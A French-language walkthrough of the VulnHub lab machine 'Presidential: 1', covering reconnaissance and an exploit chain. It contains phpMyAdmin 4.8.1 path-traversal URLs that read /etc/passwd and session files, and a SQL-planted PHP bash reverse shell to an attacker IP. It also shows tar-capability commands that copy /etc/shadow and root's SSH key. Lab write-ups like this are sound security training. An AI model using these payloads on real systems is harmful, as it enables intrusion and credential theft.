---
description: >-
  Presidential 1 VulnHub Linux machine writeup covering Web enumeration, information leakage, Virtual Hosting, and Subdomain enumeration, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Presidential: 1 VulnHub Writeup
{% embed url="https://www.vulnhub.com/entry/presidential-1,500/" %}

{% hint style="warning" %}
Skills:

* Web Enumeration
* Information Leakage
* Virtual Hosting
* Subdomain Enumeration
* Abusing phpMyAdmin - LFI to RCE (abusing PHP ID sessions)
* Cracking Hashes (User Pivoting)
* Abusing Capabilities (tar cap\_dac\_read\_search+ep) \[Privilege Escalation]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1932).png" alt=""><figcaption></figcaption></figure>

**Reconnaissance de l'adresse IP via arp-scan :**

Utilisation de la commande arp-scan pour détecter l'adresse IP de la machine:

```bash
arp-scan -I ens33 --localnet --ignoredups
```

<figure><img src="../../../.gitbook/assets/image (1933).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**\
Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap :

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 192.168.71.145 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1935).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :**\
Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,2082 192.168.71.145 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1936).png" alt=""><figcaption></figcaption></figure>

#### Analyse du serveur avec Wappalyzer :

Utilisation de Wappalyzer pour déterminer que le serveur utilise Apache et le langage de programmation PHP.

<figure><img src="../../../.gitbook/assets/image (1947).png" alt=""><figcaption></figcaption></figure>

**Identification de la version de la machine avec WhatWeb :**\
Utilisation de WhatWeb pour scanner le site internet et identifier la version de la machine (Ubuntu) et d'Apache :

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1937).png" alt=""><figcaption></figcaption></figure></div>

**Configuration du virtual hosting pour la recherche de sous-domaines:**

Avant de commencer la recherche de sous-domaines, configurez le virtual hosting pour la cible afin de mieux cibler les informations recherchées.

<figure><img src="../../../.gitbook/assets/image (1938).png" alt=""><figcaption></figcaption></figure>

**Identification des utilisateurs potentiels sur le site:**

Explorez le site pour identifier les utilisateurs potentiels. Dans ce cas, deux utilisateurs, Kelly Bowen et Hugh Morgan, sont repérés comme des points d'intérêt.

<figure><img src="../../../.gitbook/assets/image (1939).png" alt=""><figcaption></figcaption></figure>

**Recherche de répertoires avec Gobuster**

Utilisez Gobuster avec une liste de répertoires pour trouver des chemins d'accès cachés. Identifiez trois répertoires, dont l'un, "cgi-bin", présente un risque potentiel de vulnérabilité à l'attaque [shellshock](../../../web-vulnerabilities/shellshock-attack/).

```bash
gobuster dir -u http://192.168.71.145/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20 --add-slash
```

<figure><img src="../../../.gitbook/assets/image (1942).png" alt=""><figcaption></figcaption></figure>

**Recherche de fichiers avec extension PHP**

Effectuez une recherche spécifique de fichiers avec l'extension PHP en utilisant Gobuster pour trouver des fichiers pertinents. Découvrez un fichier "config.php" qui, lorsqu'il est interprété, ne révèle aucune information visible.

```bash
gobuster dir -u http://192.168.71.145/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20 --add-slash -x php
```

<figure><img src="../../../.gitbook/assets/image (1948).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1949).png" alt=""><figcaption></figcaption></figure>

**Recherche de fichiers de sauvegarde (extension .bak)**

Poursuivez la recherche en ciblant spécifiquement les fichiers de sauvegarde avec l'extension ".bak". Trouvez un fichier pertinent qui peut contenir des informations sensibles.

<figure><img src="../../../.gitbook/assets/image (1950).png" alt=""><figcaption></figcaption></figure>

**Obtention des identifiants de la base de données:**

Utilisez les informations extraites du fichier de sauvegarde ".bak" pour obtenir les identifiants de la base de données.

<figure><img src="../../../.gitbook/assets/image (1951).png" alt=""><figcaption></figcaption></figure>

**Tentative de connexion SSH:**

Tentez de vous connecter en utilisant les identifiants obtenus à travers SSH. Échouez dans la tentative en raison de l'absence d'une clé privée.

<figure><img src="../../../.gitbook/assets/image (1954).png" alt=""><figcaption></figcaption></figure>

**Vérification de la validité de l'utilisateur "votebox" sur SSH**

En raison de la version ancienne de SSH, vérifiez si l'utilisateur "votebox" est un utilisateur valide du système.

<figure><img src="../../../.gitbook/assets/image (1955).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1956).png" alt=""><figcaption></figcaption></figure>

**Découverte des sous-domaines avec Gobuster**

Utilisez Gobuster avec une liste de sous-domaines pour explorer d'éventuels sous-domaines. Cependant, cette tentative ne donne pas de résultats positifs.

```bash
gobuster vhost -u http://votenow.local/ -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 20 | grep -v "400"
```

<figure><img src="../../../.gitbook/assets/image (1943).png" alt=""><figcaption></figcaption></figure>

**Recherche alternative de sous-domaines avec un dictionnaire différent:**

Répétez la recherche de sous-domaines en utilisant un dictionnaire de répertoires différent.

<figure><img src="../../../.gitbook/assets/image (1944).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1945).png" alt=""><figcaption></figcaption></figure>

#### Identifiez vous à partir du fichier ".bak" précédemment découvert.

<figure><img src="../../../.gitbook/assets/image (1952).png" alt=""><figcaption></figcaption></figure>

**Identification de la vulnérabilité RCE dans phpMyAdmin**

Après avoir découvert que la version de phpMyAdmin est vulnérable (4.8.1), utilisez l'outil SearchExploit pour trouver des exploits correspondants, et identifiez une vulnérabilité [RCE ](../../../web-vulnerabilities/owasp-top-10-vulnerabilities/vulnerability-local-file-inclusion-to-remote-code-execution-lfi-to-rce/)(Remote Code Execution).

<figure><img src="../../../.gitbook/assets/image (1957).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1959).png" alt=""><figcaption></figcaption></figure>

## Vulnerability RCE:

Utilisez la vulnérabilité RCE en injectant le script suivant dans l'URL pour lire le fichier "/etc/passwd":

<figure><img src="../../../.gitbook/assets/image (1960).png" alt=""><figcaption></figcaption></figure>

```url
index.php?target=db_sql.php%253f/../../../../../../../../etc/passwd
```

<figure><img src="../../../.gitbook/assets/image (1961).png" alt=""><figcaption></figcaption></figure>

**Tentative de récupération de la clé privée SSH de l'utilisateur "admin"**

Tentez d'accéder à la clé privée SSH de l'utilisateur "admin" en utilisant l'URL suivante, mais rencontrez une erreur :

```url
index.php?target=db_sql.php%253f/../../../../../../../../home/admin/.ssh/id_rsa
```

<figure><img src="../../../.gitbook/assets/image (1962).png" alt=""><figcaption></figcaption></figure>

**Exploration des ports internes du réseau privé**

Utilisez l'URL suivante pour lister les ports internes du serveur depuis le fichier /proc/net/tcp :

```url
index.php?target=db_sql.php%253f/../../../../../../../../proc/net/tcp
```

<figure><img src="../../../.gitbook/assets/image (1963).png" alt=""><figcaption></figcaption></figure>

Enregistrez ces ports dans un fichier "data" pour une analyse ultérieure.

```bash
for port in $(cat data | awk '{print $2}' | awk '{print $2}' FS=":" | sort -u); do echo "[+] Port $port -> $((0x$port))"; done
```

<figure><img src="../../../.gitbook/assets/image (1964).png" alt=""><figcaption></figcaption></figure>

**Identification du répertoire contenant les sessions de phpMyAdmin**

En explorant le script, identifiez un répertoire contenant les sessions phpMyAdmin :

```url
/index.php?target=db_sql.php%253f/../../../../../../../../var/lib/php/sessions/sess_{}
```

<figure><img src="../../../.gitbook/assets/image (1965).png" alt=""><figcaption></figcaption></figure>

## Vulnerability phpmyadmin (injection de commandes)

**Utilisation du cookie de session phpMyAdmin pour une injection de commande**

<figure><img src="../../../.gitbook/assets/image (1966).png" alt=""><figcaption></figcaption></figure>

```url
index.php?target=db_sql.php%253f/../../../../../../../../var/lib/php/session/sess_38f8d56u6em5usl5fd9s9v3pe66qh7v1
```

<figure><img src="../../../.gitbook/assets/image (1967).png" alt=""><figcaption></figcaption></figure>

#### Ce fichier interprète toutes les commandes des queries.

```sql
SELECT 'testing';
```

<figure><img src="../../../.gitbook/assets/image (1969).png" alt=""><figcaption></figcaption></figure>

**Injection de commande SQL pour obtenir un** [**reverse shell**](https://www.revshells.com/)**:**

```sql
select '<?php system("bash -i >& /dev/tcp/192.168.71.128/443 0>&1"); ?>';
```

**Accès à la machine finalement réussi:**

<figure><img src="../../../.gitbook/assets/image (1970).png" alt=""><figcaption></figcaption></figure>

#### Traitement terminal pour Surmonter les Privilèges:

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

#### **Limite d'accès à /home/admin et découverte d'un mot de passe hashé:**

Constatez la restriction d'accès à /home/admin, ce qui nécessite un accès authentifié. Dans phpMyAdmin, observez l'utilisateur "admin" avec un mot de passe hashé, indiquant la nécessité de déchiffrer le mot de passe pour accéder au système de fichiers.

<figure><img src="../../../.gitbook/assets/image (1747).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1953).png" alt=""><figcaption></figcaption></figure>

## Force brute c**rackage le mot de passe:**

Créez un fichier "hash" contenant le mot de passe hashé et utilisez John the Ripper pour tenter de le casser en utilisant une liste de mots de passe (rockyou.txt dans cet exemple) :

```bash
john -w:/usr/share/wordlists/rockyou.txt hash
```

**Affichage du mot de passe déchiffré**

```bash
john --show hash
```

<figure><img src="../../../.gitbook/assets/image (1753).png" alt=""><figcaption></figcaption></figure>

#### **Migration vers l'utilisateur "admin"**

Utilisez le mot de passe déchiffré pour l'utilisateur "admin" et connectez-vous au système en tant qu'administrateur

<figure><img src="../../../.gitbook/assets/image (1748).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation (Capabilities)

```bash
getcap -r / 2>/dev/null
```

Utilisez la commande `getcap` pour explorer les capacités du système. Identifiez une capacité qui permet de lister tous les documents du système.

<figure><img src="../../../.gitbook/assets/image (1749).png" alt=""><figcaption></figcaption></figure>

**Capture du fichier /etc/shadow avec tar**

Créez un dossier dans le répertoire /tmp et incluez le fichier /etc/shadow avec la commande suivante :

```bash
tarS -cvf shadow.tar /etc/shadow
```

Décompressez l'archive dans le répertoire /tmp. En tant que créateur, modifiez les droits pour pouvoir visualiser le contenu du fichier /etc/shadow.

```bash
tar -xvf /tmp/shadow.tar -C /tmp/
chmod 644 /tmp/etc/shadow
```

<figure><img src="../../../.gitbook/assets/image (1750).png" alt=""><figcaption></figcaption></figure>

**Capture de la clé privée .ssh avec tar**

Capturez la clé privée .ssh de l'utilisateur root avec la commande suivante :

```bash
tarS -cvf id_rsa.tar /root/.ssh/id_rsa
```

<figure><img src="../../../.gitbook/assets/image (1751).png" alt=""><figcaption></figcaption></figure>

**Connexion SSH avec la clé privée capturée:**

Utilisez la clé privée capturée pour établir une connexion SSH à l'utilisateur root sur la machine locale.

```bash
ssh -i id_rsa root@localhost -p 2082
```

**Obtention de la flag : )**

<figure><img src="../../../.gitbook/assets/image (1752).png" alt=""><figcaption></figcaption></figure>
